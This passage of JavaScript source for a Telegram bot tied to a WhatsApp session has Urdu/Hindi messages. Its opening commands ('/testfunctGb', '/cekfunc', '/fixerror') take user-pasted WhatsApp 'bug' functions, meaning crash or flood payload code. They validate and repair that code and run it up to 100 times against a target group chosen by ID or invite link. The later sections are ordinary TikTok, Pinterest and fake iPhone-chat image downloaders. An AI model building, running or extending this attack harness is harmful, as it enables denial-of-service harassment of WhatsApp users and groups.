  const text = String(input || "").trim();
  const match = text.match(/chat\.whatsapp\.com\/([0-9A-Za-z]+)/i);
  return match ? match[1] : null;
}

async function resolveGbTarget(sock, q) {
  const input = String(q || "").trim();
  
  if (input.endsWith("@g.us")) return input;
  const code = extractGroupCode(input);
  if (code) {
    const info = await sock.groupGetInviteInfo(code);
    if (!info?.id) throw new Error("Link se group ID nahi mil saki.");
    return info.id.endsWith("@g.us") ? info.id : `${info.id}@g.us`;
  }
  
  return input.replace(/[^0-9]/g, "") + "@g.us";
}

// ==========================================
// /testfunctGb COMMAND
// ==========================================
bot.command("testfunctGb", checkSubscription, checkWhatsAppConnection, checkPremium, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

  try {
    const args = ctx.message.text.trim().split(/\s+/);
    const q = args[1];
    const jumlah = Math.max(1, Math.min(parseInt(args[2], 10) || 30, 100));

    if (!q) {
      return ctx.reply(
        `⚠️ 🪧 ☇ Format:\n` +
        `/testfunctGb 120363xxxx@g.us 30 (Bug function text par reply karein)\n` +
        `/testfunctGb https://chat.whatsapp.com/xxxx 20`
      );
    }

    if (!ctx.message.reply_to_message || !ctx.message.reply_to_message.text) {
      return ctx.reply("❌ ☇ Test karne ke liye .js bug function text par reply karein!");
    }

    // User-specific sender pehle, phir shared/global
    const sharedSock =
      (ctx.userSock) ||
      getSockForUser(ctx.from.id) ||
      (typeof global !== "undefined" && global.sharedSock) ||
      (typeof global !== "undefined" && global.sock) ||
      (typeof sock !== "undefined" ? sock : null);

    if (!sharedSock) {
      return ctx.reply("❌ ☇ Sender active ya connect nahi hai.");
    }

    const safeSock = typeof createSafeSock === "function" ? createSafeSock(sharedSock) : sharedSock;

    let target;
    try {
      target = await resolveGbTarget(safeSock, q);
    } catch (err) {
      console.error("[testfunctGb] Group resolve error:", err);
      return ctx.reply("❌ ☇ Link se group ID lene mein nakami. Link aur shared sender access check karein.");
    }

    const funcCode = ctx.message.reply_to_message.text;
    const match = funcCode.match(/(?:async\s+)?function\s+([a-zA-Z0-9_$]+)/);
    if (!match) {
      return ctx.reply("❌ ☇ Function format valid nahi hai! async function name(sock, target) format use karein");
    }
    const funcName = match[1];

    const cleanCode = funcCode
      .replace(/^\s*export\s+(default\s+)?/gm, "")
      .replace(/module\.exports\s*=\s*[\s\S]*$/m, "");

    const processMsg = await ctx.replyWithPhoto("https://files.catbox.moe/5f4vxu.png", {
      caption: `<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝘾𝚄𝙏𝙸𝙊𝙽 (SHARED) </blockquote>\n\n` +
               `⇢ Target: ${q}\n` +
               `⇢ Group JID: ${target}\n` +
               `⇢ Function: ${funcName}\n` +
               `⇢ Progress: [ 0 / ${jumlah} ]\n` +
               `⇢ Status: Processing...`,
      parse_mode: "HTML",
    });
    const processMessageId = processMsg.message_id;

    const sandbox = {
      console,
      Buffer,
      sock: safeSock,
      target,
      sleep,
      generateWAMessageFromContent,
      generateForwardMessageContent,
      generateWAMessage,
      prepareWAMessageMedia,
      proto,
      jidDecode,
      areJidsSameUser,
      __fn: null
    };

    const vmContext = vm.createContext(sandbox);
    vm.runInContext(`${cleanCode}\n__fn = ${funcName};`, vmContext);

    if (typeof vmContext.__fn !== "function") {
      return ctx.reply(`❌ ☇ ${funcName} valid function nahi hai.`);
    }

    let successCount = 0;
    let failCount = 0;

    for (let i = 0; i < jumlah; i++) {
      try {
        await vmContext.__fn(safeSock, target);
        successCount++;
      } catch (err) {
        failCount++;
        console.error(`[testfunctGb] Loop #${i + 1} error:`, err?.message || err);
      }

      if ((i + 1) % 5 === 0 || i === jumlah - 1) {
        await ctx.telegram.editMessageCaption(
          ctx.chat.id,
          processMessageId,
          undefined,
          `<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝘾𝚄𝙏𝙸𝙊𝙽 (SHARED) </blockquote>\n\n` +
          `⇢ Target: ${q}\n` +
          `⇢ Group JID: ${target}\n` +
          `⇢ Function: ${funcName}\n` +
          `⇢ Progress: [ ${i + 1} / ${jumlah} ] (OK: ${successCount} | Err: ${failCount})\n` +
          `⇢ Status: Sending...`,
          { parse_mode: "HTML" }
        ).catch(() => {});
      }

      if (typeof sleep === "function") {
        await sleep(1000);
      }
    }

    await ctx.telegram.editMessageCaption(
      ctx.chat.id,
      processMessageId,
      undefined,
      `<blockquote> ✅ 𝙂-𝘽𝙐𝙂 𝙎𝚄𝙲𝙲𝙀𝚂𝚂 (SHARED) </blockquote>\n\n` +
      `⇢ Target: ${q}\n` +
      `⇢ Group JID: ${target}\n` +
      `⇢ Function: ${funcName}\n` +
      `⇢ Total Loop: ${jumlah}\n` +
      `⇢ Kamyab: ${successCount} | Nakaam: ${failCount}\n` +
      `⇢ Status: Finished`,
      { parse_mode: "HTML" }
    ).catch(() => {});

  } catch (err) {
    console.error("[testfunctGb] Fatal error:", err);
    await ctx.reply(`❌ ☇ VM function chalane mein nakami: ${err?.message || err}`).catch(() => {});
  }
});

// ==========================================
// CEKFUNC COMMAND
// ==========================================
bot.command("cekfunc", checkSubscription, async (ctx) => {
    try {
        if (!ctx.message.reply_to_message || !ctx.message.reply_to_message.text) {
            return ctx.reply("❌ ☇ Check karne ke liye .js function file/text par reply karein!");
        }

        const funcCode = ctx.message.reply_to_message.text;
        const match = funcCode.match(/async function\s+(\w+)/);
        if (!match) throw new Error("Function ka naam nahi mila (async function)");

        const funcName = match[1];
        vm.runInContext(`${funcCode}\n${funcName}`, vm.createContext({ console, Buffer, sleep }));

        ctx.reply(`<blockquote>#- 𝗖𝗛𝗘𝗖𝗞 𝗙𝗨𝗡𝗖𝗧𝗜𝗢𝗡\n\n ▢ Status: Valid ✅\n ▢ Function Name: ${funcName}\n ▢ Syntax: Koi error nahi mila\n</blockquote>`, { parse_mode: "HTML" });

    } catch (err) {
        ctx.reply(`<blockquote>#- 𝗖𝗛𝗘𝗖𝗞 𝗙𝗨𝗡𝗖𝗧𝗜𝗢𝗡\n\n ▢ Status: Invalid ❌\n ▢ Error: ${err.message}\n</blockquote>`, { parse_mode: "HTML" });
    }
});

// ==========================================
// FEATURE: /fixerror
// ==========================================
bot.command("fixerror", checkSubscription, checkPremium, checkCooldown, async (ctx) => {
    try {
        const repliedMessage = ctx.message.reply_to_message;
        if (!repliedMessage || !repliedMessage.text) {
            return ctx.reply("🪧 ☇ Format: /fixerror (error wale function par reply karein)", { parse_mode: 'Markdown' });
        }

        const inputCode = repliedMessage.text;
        const loadingMsg = await ctx.reply(`🔍 *Khareed/tute hue code ka analysis aur repair ho raha hai...*`, { parse_mode: 'Markdown' });

        let cleanCode = inputCode
            .replace(/```javascript/g, '')
            .replace(/```js/g, '')
            .replace(/```/g, '')
            .trim();

        let logs = [];

        const lines = cleanCode.split('\n');
        if (lines.length > 0 && /^(async\s+)?(func|asynnsjc|functnsjsnion|[a-zA-Z0-9_]+\s+[a-zA-Z0-9_]+)/i.test(lines[0]) && !lines[0].startsWith('async function fixedBug')) {
            if (lines[0].includes('DelayInvisible') || lines[0].includes('functnsjsnion') || lines[0].includes('asynnsjc')) {
                lines.shift(); 
                cleanCode = lines.join('\n').trim();
                logs.push("• Shuru ki kharab/typo function declaration saaf ki gayi.");
            }
        }

        let fixedCode = cleanCode;

        if (fixedCode.startsWith('},') || fixedCode.startsWith(',')) {
            fixedCode = '  const msg = {\n    key: { remoteJid: target },\n    message: {\n      '+ fixedCode.replace(/^[,\}\s]+/, '');
            logs.push("• Shuru mein kata hua code mila, WhatsApp message wrapper add kiya gaya.");
        }

        const openBraces = (fixedCode.match(/\{/g) || []).length;
        const closeBraces = (fixedCode.match(/\}/g) || []).length;
        
        if (openBraces > closeBraces) {
            const diff = openBraces - closeBraces;
            fixedCode += '\n' + '}'.repeat(diff);
            logs.push(`• ${diff} closing curly braces (\`}\`) add kiye gaye.`);
        } else if (closeBraces > openBraces) {
            const diff = closeBraces - openBraces;
            fixedCode = '{'.repeat(diff) + '\n' + fixedCode;
            logs.push(`• ${diff} opening curly braces (\`{\`) add kiye gaye.`);
        }

        const openPar = (fixedCode.match(/\(/g) || []).length;
        const closePar = (fixedCode.match(/\)/g) || []).length;
        if (openPar > closePar) {
            fixedCode += ')'.repeat(openPar - closePar);
            logs.push(`• ${openPar - closePar} closing parentheses (\`)\`) add kiye gaye.`);
        } else if (closePar > openPar) {
            const diff = closePar - openPar;
            fixedCode = '(' .repeat(diff) + fixedCode;
            logs.push(`• ${diff} opening parentheses (\`(\`) add kiye gaye.`);
        }

        if (!fixedCode.includes('async function') && !fixedCode.includes('function')) {
            fixedCode = `async function fixedBug(sock, target) {\n${fixedCode}\n}`;
            logs.push("• Raw code ko \`async function fixedBug(sock, target)\` mein wrap kiya gaya.");
        } else if (!fixedCode.trim().startsWith('async function fixedBug')) {
            fixedCode = `async function fixedBug(sock, target) {\n${fixedCode}\n}`;
        }

        try {
            new Function('sock', 'target', fixedCode);
            if (logs.length === 0) {
                logs.push("• Code ka structure bilkul sahi hai.");
            }
        } catch (syntaxErr) {
            logs.push(`⚠️ *Parser Note:* ${syntaxErr.message}`);
            if (!fixedCode.trim().endsWith('}')) {
                fixedCode += '\n}';
                logs.push("• Aakhir mein closing brace add kiya gaya.");
            }
        }

        const explanationText = logs.length > 0 ? logs.join('\n') : "Structure safe hai.";
        const truncatedFixed = fixedCode.length > 3500 ? fixedCode.substring(0, 3500) + "\n// ... (zyada lamba hone ki wajah se cut kiya gaya)" : fixedCode;

        const responseText = 
            `🛠 ── 「 **FIX ERROR RESULT** 」 ── 🛠\n\n` +
            `💡 *Analysis aur Repair Report:*\n${explanationText}\n\n` +
            `✨ *Theek Kiya Gaya Function:*\n\`\`\`javascript\n${truncatedFixed}\n\`\`\`\n\n` +
            `🚀 _Fixed by @rizohacker34_`;

        await ctx.reply(responseText, { parse_mode: 'Markdown' });

    } catch (e) {
        await ctx.reply(`❌ Error aaya: \`${e.message}\``, { parse_mode: 'Markdown' });
    }
});

bot.hears(/^(?:\/tiktok(?:\s+\S+)?|https?:\/\/(?:vm\.tiktok\.com|vt\.tiktok\.com|www\.tiktok\.com)\/[^\s]+)$/, async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();

  const matchUrl = text.match(/(https?:\/\/(?:vm\.tiktok\.com|vt\.tiktok\.com|www\.tiktok\.com)\/[^\s]+)/);
  
  if (text.startsWith('/tiktok') && !matchUrl) {
    const petunjuk = `💡 TIKTOK DOWNLOADER KA TARIKA\n\nBaraye meharbani command ke sath TikTok video ka link/URL dein.\n\n📌 Misaal:\n/tiktok [https://vt.tiktok.com/abcde123/](https://vt.tiktok.com/abcde123/)\n\nℹ️ Tip: Aap /tiktok likhe baghair bhi direct TikTok link bhej sakte hain!`;

    return ctx.reply(blockQuote(petunjuk), { parse_mode: "HTML" });
  }

  if (!matchUrl) return;

  const url = matchUrl[1];

  const loadingMsg = await ctx.reply(blockQuote("⏳ TikTok link mil gaya, intezar karein..."), { parse_mode: "HTML" });

  const providers = [
    { name: "V3 (TikWM)", run: () => downloadV3(url, chatId, ctx) },
    { name: "V6 (HD Quality)", run: () => downloadV6(url, chatId, ctx) },
    { name: "V5 (Multi Complete)", run: () => downloadV5(url, chatId, ctx) },
    { name: "V1 (Support Slide)", run: () => downloadV1(url, chatId, ctx) },
    { name: "V2 (Support Slide)", run: () => downloadV2(url, chatId, ctx) },
    { name: "V4 (Backup)", run: () => downloadV4(url, chatId, ctx) }
  ];

  let success = false;

  for (const provider of providers) {
    try {
      console.log(`Server ${provider.name} try ho raha hai...`);
      success = await provider.run();
      if (success) {
        await ctx.telegram.editMessageText(
          chatId, 
          loadingMsg.message_id, 
          undefined, 
          blockQuote(`✅ Server ${provider.name} se kamyab!`), 
          { parse_mode: "HTML" }
        );
        setTimeout(() => {
          ctx.telegram.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});
        }, 3000);
        break;
      }
    } catch (err) {
      console.error(`Server ${provider.name} par nakami:`, err.message);
    }
  }

  if (!success) {
    await ctx.telegram.editMessageText(
      chatId, 
      loadingMsg.message_id, 
      undefined, 
      blockQuote("❌ TikTok video download nahi ho saki. Sab servers down hain ya video private hai."), 
      { parse_mode: "HTML" }
    );
  }
});
async function downloadV3(url, chatId, ctx) {
  const { data } = await axios.get(`https://www.tikwm.com/api/`, { params: { url } });
  if (data.code !== 0) return false;

  const res = data.data;
  const rawCaption = `🎵 TikTok Downloader (V3)\n\n👤 Author : ${res.author.nickname}\n📌 Title : ${res.title || "No Title"}\n❤️ Likes : ${res.digg_count}\n💬 Comments : ${res.comment_count}\n🔁 Share : ${res.share_count}`;

  await ctx.replyWithPhoto(res.play, { caption: blockQuote(rawCaption), parse_mode: "HTML" });

  if (res.music) {
    await ctx.replyWithAudio(res.music, {
      title: toSmallCaps(res.music_info?.title || "TikTok Audio"),
      performer: toSmallCaps(res.music_info?.author || "TikTok")
    });
  }
  return true;
}

async function downloadV6(url, chatId, ctx) {
  const { data } = await axios.get(`https://api.ikyyxd.my.id/download/tiktokv4`, { params: { url } });
  if (!data.status) return false;

  const res = data.result;
  const rawCaption = `🎵 TikTok Downloader V6 (HD)\n\n👤 Author : ${res.author.nickname} (@${res.author.username})\n⏱ Duration : ${res.duration}s\n📦 Size : ${res.quality.size}\n📺 HD : ${res.quality.is_hd ? "Yes" : "No"}`;

  if (res.media?.nowm) {
    await ctx.replyWithPhoto(res.media.nowm, { caption: blockQuote(rawCaption), parse_mode: "HTML" });
  } else if (res.media?.wm) {
    await ctx.replyWithPhoto(res.media.wm, { caption: blockQuote(rawCaption + "\n🎬 (Watermark)"), parse_mode: "HTML" });
  }
  return true;
}

async function downloadV5(url, chatId, ctx) {
  const { data } = await axios.get(`https://api.ikyyxd.my.id/download/tiktokv3`, { params: { url } });
  if (!data.status) return false;

  const res = data.result;
  const rawCaption = `🎵 TikTok Downloader V5\n\n👤 Author : ${res.creator.nickname} (@${res.creator.username})\n📌 Caption : ${res.caption || "-"}\n👁 Views : ${res.stats.views}\n❤️ Likes : ${res.stats.likes}`;

  if (res.download?.nowm) {
    await ctx.replyWithPhoto(res.download.nowm, { caption: blockQuote(rawCaption), parse_mode: "HTML" });
  } else if (res.download?.wm) {
    await ctx.replyWithPhoto(res.download.wm, { caption: blockQuote(rawCaption + "\n🎬 (Watermark)"), parse_mode: "HTML" });
  }

  if (res.download?.audio) {
    await ctx.replyWithAudio(res.download.audio, { 
      title: toSmallCaps("TikTok Audio"), 
      performer: toSmallCaps(res.creator.nickname) 
    });
  }
  return true;
}

async function downloadV1(url, chatId, ctx) {
  const { data } = await axios.get(`https://api.ikyyxd.my.id/download/tiktok`, { params: { apikey: "kyzz", query: url } });
  if (!data.status) return false;

  const res = data.result;
  const media = [];

  if (res.video) {
    media.push({ type: "video", media: res.video, caption: blockQuote("🎵 TikTok Video (V1)") });
  }

  if (res.slides?.length) {
    for (let idx = 0; idx < res.slides.length; idx++) {
      const sl = res.slides[idx];
      media.push({
        type: "photo",
        media: sl.img_result,
        caption: idx === 0 && !res.video ? blockQuote("🎵 TikTok Slide (V1)") : undefined
      });
    }
  }

  for (let i = 0; i < media.length; i += 10) {
    const batch = media.slice(i, i + 10);
    if (batch.length === 1) {
      await ctx.replyWithPhoto(batch[0].media, { caption: batch[0].caption, parse_mode: "HTML" });
    } else {
      const group = [];
      for (let j = 0; j < batch.length; j++) {
        const m = batch[j];
        group.push({
          type: m.type,
          media: m.media,
          caption: m.caption,
          parse_mode: "HTML"
        });
      }
      await ctx.telegram.sendMediaGroup(chatId, group);
    }
  }

  if (res.audio) {
    await ctx.replyWithAudio(res.audio, { caption: blockQuote("🎵 Audio TikTok"), parse_mode: "HTML" });
  }
  return true;
}

async function downloadV2(url, chatId, ctx) {
  const { data } = await axios.get(`https://api.ikyyxd.my.id/download/tiktokv2`, { params: { url } });
  if (!data.status) return false;

  const res = data.result;
  const media = [];

  if (Array.isArray(res.video)) {
    for (const v of res.video) media.push({ type: "video", media: v });
  }
  if (Array.isArray(res.audio)) {
    for (const a of res.audio) media.push({ type: "audio", media: a });
  }

  const rawCaption = res.title ? `🎵 ${res.title}` : undefined;
  const videos = media.filter(m => m.type === "video");

  if (videos.length > 0) {
    let batchIndex = 0;
    for (let i = 0; i < videos.length; i += 10) {
      const slice = videos.slice(i, i + 10);
      const group = [];
      for (let idx = 0; idx < slice.length; idx++) {
        const m = slice[idx];
        const showCaption = batchIndex === 0 && idx === 0 && rawCaption;
        group.push({
          type: "video",
          media: m.media,
          caption: showCaption ? blockQuote(rawCaption) : undefined,
          parse_mode: "HTML"
        });
      }
      await ctx.telegram.sendMediaGroup(chatId, group);
      batchIndex++;
    }
  }

  const audios = media.filter(m => m.type === "audio");
  for (const a of audios) {
    await ctx.replyWithAudio(a.media);
  }
  return true;
}

async function downloadV4(url, chatId, ctx) {
  const { data } = await axios.get(`https://tikdown.ikyzxz.my.id/api/v1`, { params: { url } });
  if (!data.status) return false;

  const res = data; 
  const rawCaption = `🎵 TikTok Downloader V4\n\n📌 Title : ${res.title || "No Title"}\n👤 Author : ${res.author || "Unknown"}`;

  if (!res.download?.nowm) return false;

  await ctx.replyWithPhoto(res.download.nowm, { caption: blockQuote(rawCaption), parse_mode: "HTML" });

  if (res.download?.mp3) {
    await ctx.replyWithAudio(res.download.mp3, {
      title: toSmallCaps(res.title || "TikTok Audio"),
      performer: toSmallCaps(res.author || "TikTok")
    });
  }
  return true;
}

const pinMemory = {};

function toSmallCaps(text) {
  const map = {
    'a':'ᴀ','b':'ʙ','c':'ᴄ','d':'ᴅ','e':'ᴇ','f':'ꜰ','g':'ɢ','h':'ʜ','i':'ɪ',
    'j':'ᴊ','k':'ᴋ','l':'ʟ','m':'ᴍ','n':'ɴ','o':'ᴏ','p':'ᴘ','q':'ǫ','r':'ʀ',
    's':'ꜱ','t':'ᴛ','u':'ᴜ','v':'ᴠ','w':'ᴡ','x':'x','y':'ʏ','z':'ᴢ',
    'A':'ᴀ','B':'ʙ','C':'ᴄ','D':'ᴅ','E':'ᴇ','F':'ꜰ','G':'ɢ','H':'ʜ','I':'ɪ',
    'J':'ᴊ','K':'ᴋ','L':'ʟ','M':'ᴍ','N':'ɴ','O':'ᴏ','P':'ᴘ','Q':'ǫ','R':'ʀ',
    'S':'ꜱ','T':'ᴛ','U':'ᴜ','V':'ᴠ','W':'ᴡ','X':'x','Y':'ʏ','Z':'ᴢ'
  };
  return text.split('').map(c => map[c] || c).join('');
}

function blockQuote(text) {
  return `<blockquote>${toSmallCaps(text)}</blockquote>`;
}

bot.command('pinterest', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text || "";
  const match = text.match(/^\/pinterest(?:\s+(.+))?/i);
  const query = match && match[1] ? match[1].trim() : "";
  
  const replyOpt = {
    reply_to_message_id: ctx.message.message_id,
    parse_mode: 'HTML'
  };

  if (!query) {
    return ctx.reply(
      blockQuote('❌ ǫᴜᴇʀʏ ʟɪᴋʜᴇɪɴ!\n\n📌 ᴍɪsᴀᴀʟ:\n/pinterest anime girl\n/pinterest aesthetic wallpaper'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }

  const loading = await ctx.reply(
    blockQuote('🔎 ᴛᴀsᴡᴇᴇʀᴇɪɴ ᴛᴀʟᴀsʜ ʜᴏ ʀᴀʜɪ ʜᴀɪɴ...'),
    { ...replyOpt, parse_mode: 'HTML' }
  );

  try {
    const { data } = await axios.get(
      'https://api.siputzx.my.id/api/s/pinterest',
      { params: { query, type: 'image' } }
    );

    if (!data?.data || data.data.length === 0) {
      await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});
      return ctx.reply(
        blockQuote('❌ ᴋᴜᴄʜ ɴᴀʜɪ ᴍɪʟᴀ!\n📌 ᴋᴏɪ ᴀᴜʀ ʟᴀғᴢ ᴛʀʏ ᴋᴀʀᴇɪɴ: anime, wallpaper, aesthetic'),
        {
          ...replyOpt,
          reply_markup: {
            inline_keyboard: [
              [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
            ]
          }
        }
      );
    }

    const key = Math.random().toString(36).substring(2, 9);
      pinMemory[key] = {
      results: data.data.filter(v => v.image_url),
      index: 0,
      chatId,
      replyTo: ctx.message.message_id
    };

    await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});
    await sendPin(ctx, key);

  } catch (err) {
    await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});
    await ctx.reply(
      blockQuote('❌ ᴅᴀᴛᴀ ʟᴇɴᴇ ᴍᴇɪɴ ᴇʀʀᴏʀ!'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }
});

bot.action(/^pin_next_(.+)$/, async (ctx) => {
  const key = ctx.match[1];
  const chatId = ctx.chat.id;
  const messageId = ctx.callbackQuery.message.message_id;

  if (!pinMemory[key]) {
    return ctx.answerCbQuery(
      toSmallCaps('❌ Session expire ho gaya, dobara search karein!'),
      { show_alert: true }
    );
  }

  await ctx.answerCbQuery(
    toSmallCaps('⏳ Agli 10 tasweerein aa rahi hain...')
  );

  await ctx.telegram.deleteMessage(chatId, messageId).catch(() => {});
  await sendPin(ctx, key);
});

// === SEND PIN ===
async function sendPin(ctx, key) {
  const data = pinMemory[key];
  const chatId = ctx.chat.id;

  if (!data) {
    return ctx.reply(
      blockQuote('❌ ᴅᴀᴛᴀ ᴇxᴘɪʀᴇᴅ ʏᴀ ɴᴀʜɪ ᴍɪʟᴀ!'),
      {
        parse_mode: 'HTML',
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }

  const replyOpt = {
    reply_to_message_id: data.replyTo,
    parse_mode: 'HTML'
  };

  const start = data.index;
  const end = start + 10;
  const slice = data.results.slice(start, end);

  if (!slice.length) {
    return ctx.reply(
      blockQuote('❌ sᴀʙ ᴛᴀsᴡᴇᴇʀᴇɪɴ ᴅɪᴋʜᴀ ᴅɪ ɢᴀʏɪ ʜᴀɪɴ!'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }

  const page = Math.floor(start / 10) + 1;
  const caption = blockQuote(`🐱 ᴘɪɴᴛᴇʀᴇsᴛ ʀᴇsᴜʟᴛ\n📌 sᴀғʜᴀ: ${page}`);

  const media = [];
  for (let i = 0; i < slice.length; i++) {
    const v = slice[i];
    media.push({
      type: 'photo',
      media: v.image_url,
      caption: i === 0 ? caption : undefined,
      parse_mode: 'HTML'
    });
  }

  try {
    await ctx.telegram.sendMediaGroup(chatId, media);
    data.index += 10;

    if (data.index >= data.results.length) {
      return ctx.reply(
        blockQuote('✨ sᴀʙ ᴛᴀsᴡᴇᴇʀᴇɪɴ ᴅɪᴋʜᴀ ᴅɪ ɢᴀʏɪ ʜᴀɪɴ.'),
        {
          ...replyOpt,
          reply_markup: {
            inline_keyboard: [
              [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
            ]
          }
        }
      );
    }

    return ctx.reply(
      blockQuote('➡️ ᴀɢʟɪ 10 ᴛᴀsᴡᴇᴇʀᴇɪɴ ᴅᴇᴋʜᴇɪɴ?'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: 'ɴᴇxᴛ 10 ➡️', callback_data: `pin_next_${key}` }],
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  } catch (error) {
    console.error('sendMediaGroup error:', error);
    await ctx.reply(
      blockQuote('❌ ᴛᴀsᴡᴇᴇʀᴇɪɴ ʙʜᴇᴊɴᴇ ᴍᴇɪɴ ɴᴀᴋᴀᴍɪ. ᴋᴜᴄʜ ᴜʀʟs ᴋʜᴀʀᴀʙ ʜᴏ sᴀᴋᴛɪ ʜᴀɪɴ.'),
      {
        ...replyOpt,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }
}

bot.command(['ssipon', 'iqc'], async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text || "";
  const match = text.match(/^\/(?:ssipon|iqc)(?:\s+(.+))?$/i);
  const input = match && match[1] ? match[1].trim() : "";

  if (!input) {
    return ctx.reply(
      `<blockquote>⚠️ ɪsᴛᴇᴍᴀᴀʟ ᴋᴀ ᴛᴀʀɪǫᴀ:

/ɪǫᴄ &lt;ᴛᴇxᴛ&gt;

ᴍɪsᴀᴀʟ:
/ɪǫᴄ ʜᴇʟʟᴏ, ɢᴏᴏᴅ ɴɪɢʜᴛ!

ʏᴀ ᴄᴜsᴛᴏᴍ ᴛɪᴍᴇ:
/ɪǫᴄ ʜᴇʟʟᴏ | 22:15 | 22:15</blockquote>`,
      {
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }

  const now = new Date();
  const timeOptions = { timeZone: "Asia/Jakarta", hour: "2-digit", minute: "2-digit", hour12: false };
  const currentTime = now.toLocaleTimeString("id-ID", timeOptions).replace(".", ":");

  let textParam = input;
  let chatTimeParam = currentTime;
  let statusBarTimeParam = currentTime;

  if (input.includes("|")) {
    const parts = input.split("|").map(p => p.trim());
    textParam = parts[0] || "Hello";
    chatTimeParam = parts[1] || currentTime;
    statusBarTimeParam = parts[2] || parts[1] || currentTime;
  }

  const waitMsg = await ctx.reply(
    `<blockquote>🎨 ɪᴘʜᴏɴᴇ ǫᴜᴏᴛᴇ ʙᴀɴ ʀᴀʜᴀ ʜᴀɪ...</blockquote>`,
    {
      parse_mode: "HTML",
      reply_to_message_id: ctx.message.message_id
    }
  );

  try {
    await ctx.telegram.sendChatAction(chatId, "upload_photo");

    const apiUrl = `https://api.ikyyxd.my.id/canvas/iqc?text=${encodeURIComponent(textParam)}&chatTime=${encodeURIComponent(chatTimeParam)}&statusBarTime=${encodeURIComponent(statusBarTimeParam)}`;

    const { data } = await axios.get(apiUrl, { timeout: 25000 });

    let imageUrl = null;
    if (typeof data === 'string' && data.startsWith('http')) {
      imageUrl = data;
    } else if (data) {
      imageUrl = data.result || data.url || data.data || (data.status && data.result?.url ? data.result.url : null);
    }

    if (!imageUrl && data && data.status === false) {
      return ctx.telegram.editMessageText(
        chatId,
        waitMsg.message_id,
        undefined,
        `<blockquote>❌ ɪǫᴄ ᴛᴀsᴡᴇᴇʀ ʙᴀɴᴀɴᴇ ᴍᴇɪɴ ɴᴀᴋᴀᴍɪ. ᴛᴇxᴛ ᴢʏᴀᴅᴀ ʟᴀᴍʙᴀ ɴᴀ ʜᴏ.</blockquote>`,
        {
          parse_mode: "HTML"
        }
      );
    }

    await ctx.telegram.deleteMessage(chatId, waitMsg.message_id).catch(() => {});

    const targetUrl = imageUrl || apiUrl;

    await ctx.replyWithPhoto(targetUrl, {
      caption: `<blockquote>✨ ɪᴘʜᴏɴᴇ ᴄʜᴀᴛ ɢᴇɴᴇʀᴀᴛᴏʀ\n💬 "${textParam}"</blockquote>`,
      parse_mode: "HTML",
      reply_to_message_id: ctx.message.message_id,
      reply_markup: {
        inline_keyboard: [
          [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/makloenggels", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
        ]
      }
    });

  } catch (error) {
    console.error("Error /iqc command:", error.message);

    try {
      const directApiUrl = `https://api.ikyyxd.my.id/canvas/iqc?text=${encodeURIComponent(textParam)}&chatTime=${encodeURIComponent(chatTimeParam)}&statusBarTime=${encodeURIComponent(statusBarTimeParam)}`;

      await ctx.telegram.deleteMessage(chatId, waitMsg.message_id).catch(() => {});
      await ctx.replyWithPhoto(directApiUrl, {
        caption: `<blockquote>✨ ɪᴘʜᴏɴᴇ ᴄʜᴀᴛ ɢᴇɴᴇʀᴀᴛᴏʀ\n💬 "${textParam}"</blockquote>`,
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
        reply_markup: {
          inline_keyboard: [
